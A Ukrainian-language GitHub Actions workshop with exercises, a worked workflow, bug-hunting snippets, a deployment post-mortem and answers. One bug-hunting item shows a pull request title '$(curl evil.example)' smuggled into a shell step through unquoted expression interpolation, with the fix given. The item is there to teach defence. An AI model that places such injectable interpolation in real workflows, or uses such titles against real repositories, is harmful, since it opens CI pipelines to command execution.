# Практикум з GitHub Actions

Прочитане забувається за тиждень, зроблене — за роки. Тут десять завдань, кожне з готовим критерієм «зроблено», і вісім зламаних workflow, у яких треба знайти помилку до запуску. Для більшості вистачить локального комп'ютера з Docker.

Пов'язані нотатки: [[29 Налагодження workflow]], [[33 Співбесіда з GitHub Actions]], [[32 Повний конвеєр від коміту до продакшну]], [[GitHub Actions — зміст]].

---

## 1. Робоче місце

```bash
brew install actionlint act zizmor gh
```

```bash
mkdir actions-lab && cd actions-lab && git init -b main
mkdir -p .github/workflows
```

Цикл: написати → `actionlint` → `act -j назва` → і лише тоді push у власний тестовий репозиторій. Що `act` не покаже: environments, OIDC, схвалення, кеш за гілками, черги.

## 2. Десять завдань

| № | Завдання | Зроблено, коли | Нотатка |
|---|---|---|---|
| 1 | Workflow, що друкує подію, гілку й короткий хеш | `act push` і `act pull_request` дають різне | [[03 Події запуску workflow\|03]], [[08 Вирази й контексти\|08]] |
| 2 | Три jobs ромбом: `a` → `b`, `c` → `d` | `act -l` показує три хвилі | [[05 Jobs, steps і залежності\|05]] |
| 3 | Звіт про провал, який з'являється лише після провалу | навмисно зламаний тест дає звіт, зелений — ні | [[09 Умови if і функції стану\|09]] |
| 4 | Версія з `package.json` в іншому job | порожнє значення валить job із поясненням | [[11 Outputs, підсумки й команди журналу\|11]] |
| 5 | Matrix, список якої складає скрипт | новий файл у папці додає job | [[12 Matrix — багато варіантів одного job\|12]] |
| 6 | Тести з PostgreSQL | два варіанти: `localhost` та ім'я сервісу | [[18 Контейнери й сервіси в jobs\|18]] |
| 7 | Composite action з входом і виходом | `zizmor` не знаходить ін'єкцій | [[27 Власні actions\|27]] |
| 8 | Reusable workflow, викликаний двічі з різними входами | у журналі `caller / job` двічі | [[26 Перевикористання workflow\|26]] |
| 9 | JavaScript action без бібліотек | є тест на успіх і на провал | [[27 Власні actions\|27]] |
| 10 | Конвеєр: перевірка → образ → smoke → «викладання» скриптом | зламаний `/health` зупиняє все до викладання | [[32 Повний конвеєр від коміту до продакшну\|32]] |

## 3. Розв'язок завдання 3 і 4 разом

`.github/workflows/report.yml`:

```yaml
name: Report
on: push

defaults:
  run:
    shell: bash

jobs:
  meta:
    runs-on: ubuntu-latest
    outputs:
      version: ${{ steps.v.outputs.version }}
    steps:
      - uses: actions/checkout@v7
      - id: v
        run: echo "version=$(jq -er .version package.json)" >> "$GITHUB_OUTPUT"

  test:
    needs: meta
    runs-on: ubuntu-latest
    env:
      VERSION: ${{ needs.meta.outputs.version }}
    steps:
      - uses: actions/checkout@v7
      - run: ': "${VERSION:?meta did not return a version}"'
      - id: unit
        run: echo "testing $VERSION"; exit 1
      - if: failure() && steps.unit.outcome == 'failure'
        run: echo "report for $VERSION"
```

```text
meta | → success
test | testing 1.4.0
test | report for 1.4.0
test | → failure
```

`jq -e` повертає помилку, якщо поля немає, тож порожня версія не пройде далі непоміченою.

### Ключовий приклад: знайти помилку трьома способами

```yaml
name: Deploy
on: push
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: npm test | tee log.txt
  deploy:
    runs-on: ubuntu-latest
    if: github.ref == 'main'
    steps:
      - run: ./deploy.sh
```

1. **Рядок за рядком.** `npm test` без checkout і `npm ci` — упаде. Конвеєр без `pipefail` — не впаде! `deploy` без `needs`. `github.ref` дорівнює `refs/heads/main`, а не `main`. `deploy` без checkout. Немає `permissions`, `timeout-minutes`.
2. **Уявити запуск.** Push у `main`: обидва jobs стартують разом. `deploy` пропущено, бо умова хибна. `test` зелений, хоча `package.json` немає. Підсумок: усе зелене, нічого не зроблено.
3. **Інструментом.** `actionlint` не помітить жодної з цих помилок: файл синтаксично правильний. Змістові помилки ловить лише розуміння.

**Урок:** «зелене» означає «жодна команда не повернула помилку». Чи виконалося те, що треба, — окреме питання.

## 4. Знайдіть помилку

**А.** Версія Node виявилася 22.1 замість 22.10.

```yaml
strategy:
  matrix:
    node: [22.10, 24.4]
```

**Б.** Звіт ніколи не завантажується, коли тести падають.

```yaml
steps:
  - run: npm test
  - if: steps.test.outcome == 'failure'
    uses: actions/upload-artifact@v7
```

**В.** Job виконується завжди, навіть для чернеток.

```yaml
if: ${{ github.event_name == 'pull_request' }} && ${{ !github.event.pull_request.draft }}
```

**Г.** Checkout приватного репозиторію: `Repository not found`.

```yaml
permissions:
  id-token: write
```

**Ґ.** Кеш не змінюється вже два місяці.

```yaml
key: deps-${{ runner.os }}
```

**Д.** Друкується порожній рядок.

```yaml
steps:
  - run: |
      echo "TAG=v1" >> "$GITHUB_ENV"
      echo "${{ env.TAG }}"
```

**Е.** Після третього злиття поспіль друга версія пакета не опублікована.

```yaml
concurrency:
  group: publish
```

**Є.** Назва PR `$(curl evil.example)` щось робить.

```yaml
run: ./check-title.sh "${{ github.event.pull_request.title }}"
```

| | Причина | Виправлення |
|---|---|---|
| А | число `22.10` = `22.1` | `'22.10'` |
| Б | немає `id: test` і невидимий `success()` | `id`, `if: failure() && …` |
| В | текст поза дужками — рядок істинний | один вираз у дужках |
| Г | `contents` стало `none` | додати `contents: read` |
| Ґ | сталий ключ не перезаписується | `hashFiles(…)` |
| Д | вклеєно до запису | змінна оболонки або наступний крок |
| Е | черга довжиною один | `queue: max` |
| Є | підставлення до Bash | через `env` |

## 5. Розбір аварії

Прочитайте журнал і складіть пояснення до того, як дивитися відповідь.

```text
14:02  A злито в main, запуск 201: збірка образу 9 хв
14:05  B злито в main, запуск 202: збірка образу 2 хв (кеш)
14:08  запуск 202: deploy production, успіх
14:12  запуск 201: deploy production, успіх
14:20  користувачі: виправлення з B не працює
```

Обидва запуски зелені. Старіший коміт A викладено **після** новішого B: група `concurrency` стояла на job `deploy`, а не на workflow, і пустила їх у порядку готовності. Виправлення: група на весь workflow, або перевірка «чи це досі останній коміт» перед викладанням, або викладання лише вперед. І `verify`, що звіряє версію, тут **не** допоміг би: A справді викладено.

## 6. План на два тижні

| Дні | Що |
|---|---|
| 1–2 | нотатки 01–05, завдання 1–2 |
| 3–4 | 06–11, завдання 3–4 |
| 5–6 | 12–16, завдання 5 |
| 7–8 | 17–19, завдання 6 |
| 9–10 | 20–25, перевірити свої репозиторії `zizmor` |
| 11–12 | 26–31, завдання 7–9 |
| 13–14 | 32–33, завдання 10, відповіді вголос |

## 7. Кілька способів зрозуміти

- **Ламати навмисно.** Додайте `exit 1` у кожен крок по черзі й передбачте колір усіх jobs.
- **Пояснити рядок.** Візьміть чужий `ci.yml` з відомого проєкту й про кожен рядок скажіть, що буде без нього.
- **Перекласти.** Той самий конвеєр звичайним Bash-скриптом: побачите, що саме Actions робить за вас.

## 8. Передбачте

1. У завданні 2 `b` падає. Стан `d`?

*Міркування:* `skipped`; `c` завершиться нормально.

2. У завданні 5 папка порожня.

*Міркування:* помилка matrix без `if` на порожній список.

3. У завданні 10 образ зібрано, `/health` не відповідає.

*Міркування:* smoke падає, «викладання» пропущено, контейнер прибирає крок `if: always()`.

## 9. Типові помилки

| Помилка | Чому так | Як правильно |
|---|---|---|
| Писати все відразу | десять помилок в одному запуску | крок → запуск → крок |
| Вчитися на робочому репозиторії | страшно ламати | окремий тестовий |
| Копіювати без розуміння | невідомо, що прибрати | питання «що без цього?» |
| Вірити зеленому `act` | інше середовище | фінальна перевірка на GitHub |

## 10. Задачі

### Рівень 1

1. Напишіть workflow, що запускається вручну й друкує дату в UTC.
2. Додайте тайм-аут 5 хвилин.
3. Обмежте права до читання коду.
4. Зробіть так, щоб він запускався ще й щопонеділка о 6:20 за Києвом.
5. Скасовуйте попередній запуск тієї самої гілки.

### Рівень 2

6. Крок, який виконується, лише якщо змінено `package-lock.json` (є output `lock`).
7. Умова job: PR зі свого репозиторію, не чернетка.
8. Збережіть `report/` на 5 днів навіть після провалу.
9. Два реєстри: на `main` публікувати в `ghcr.io`, у PR — ні.
10. Коментар із результатом, що оновлюється, а не множиться.

### Рівень 3

11. Напишіть `gate`, що терпить пропущені jobs, але не провалені й не скасовані.
12. Є п'ять однакових `ci.yml` у п'яти репозиторіях. План переходу з командами й порядком.
13. Перепишіть зламаний `Deploy` з розділу 3 повністю.
14. Складіть перевірку, яка не дасть злити workflow із `pull_request_target`.
15. Виміряйте свій найповільніший workflow і запишіть три зміни з очікуваним виграшем.

## Відповіді

1. `on: workflow_dispatch`, крок `run: date -u`.
2. `timeout-minutes: 5` на job.
3. `permissions: contents: read`.
4. `schedule: - cron: '20 6 * * 1'` з `timezone: Europe/Kyiv`.
5. `concurrency: group: ${{ github.workflow }}-${{ github.ref }}`, `cancel-in-progress: true`.
6. `if: steps.diff.outputs.lock == 'true'`.
7. `if: github.event.pull_request.head.repo.full_name == github.repository && !github.event.pull_request.draft`.
8. `if: ${{ !cancelled() }}`, `upload-artifact`, `path: report/`, `retention-days: 5`.
9. `push: ${{ github.event_name != 'pull_request' }}` у `build-push-action`.
10. `gh pr comment "$N" --edit-last --create-if-none --body-file report.md`.
11. `if: always()`; `RESULTS` через `join(needs.*.result, ' ')`; `case "$RESULTS" in *failure*|*cancelled*) exit 1 ;; esac`.
12. Порівняти файли й вибрати спільне; створити репозиторій із reusable workflow і тегом `v1`; перевести один проєкт, порівняти час і результат; решту — по одному PR; правило гілки оновити на нову назву перевірки; увімкнути Dependabot.
13. `on: push: branches: [main]`; `permissions: contents: read`; `defaults: run: shell: bash`; `test` із checkout, `setup-node`, `npm ci`, `npm test`; `deploy` із `needs: test`, checkout, `environment: production`, `concurrency`, `timeout-minutes`.
14. Крок `if grep -rnE '^\s*pull_request_target:?' .github/workflows; then exit 1; fi` в обов'язковому job, а надійніше — `zizmor` (правило `dangerous-triggers`) або політика організації на події.
15. `gh api …/runs/<id>/jobs` для тривалостей; критичний шлях; для кожної зміни — передбачення й вимірювання після неї.
